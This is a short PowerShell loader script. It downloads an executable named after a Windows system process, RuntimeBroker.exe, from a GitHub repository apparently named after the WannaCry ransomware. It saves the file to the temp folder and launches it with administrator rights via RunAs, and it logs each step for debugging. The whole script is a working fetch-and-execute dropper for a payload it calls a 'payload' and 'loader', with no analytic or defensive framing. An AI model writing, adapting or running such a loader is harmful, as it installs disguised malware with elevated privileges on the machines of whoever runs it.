$ErrorActionPreference = 'Continue'
$p = "$env:TEMP\rb_loader.exe"
$log = "$env:TEMP\a_log.txt"
"--- start $(Get-Date) ---" | Out-File $log
Write-Host "[1] clearing old payload"
Remove-Item $p -Force -EA SilentlyContinue

Write-Host "[2] downloading"
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
try {
    (New-Object Net.WebClient).DownloadFile('https://github.com/pika15zx/wanacry/raw/refs/heads/main/RuntimeBroker.exe', $p)
    Write-Host "[2] download ok"
} catch {
    Write-Host "[2] download FAILED: $($_.Exception.Message)"
}

Write-Host "[3] exists: $(Test-Path $p)"
if (Test-Path $p) {
    Write-Host "[3] size: $((Get-Item $p).Length) bytes"
}

Write-Host "[4] firing RunAs"
try {
    $sp = Start-Process $p -Verb RunAs -PassThru -ErrorAction Stop
    Write-Host "[4] Start-Process returned, pid=$($sp.Id)"
} catch {
    Write-Host "[4] RunAs FAILED: $($_.Exception.Message)"
}

Write-Host "[5] done. window stays 30s for you to read."
Start-Sleep -Seconds 30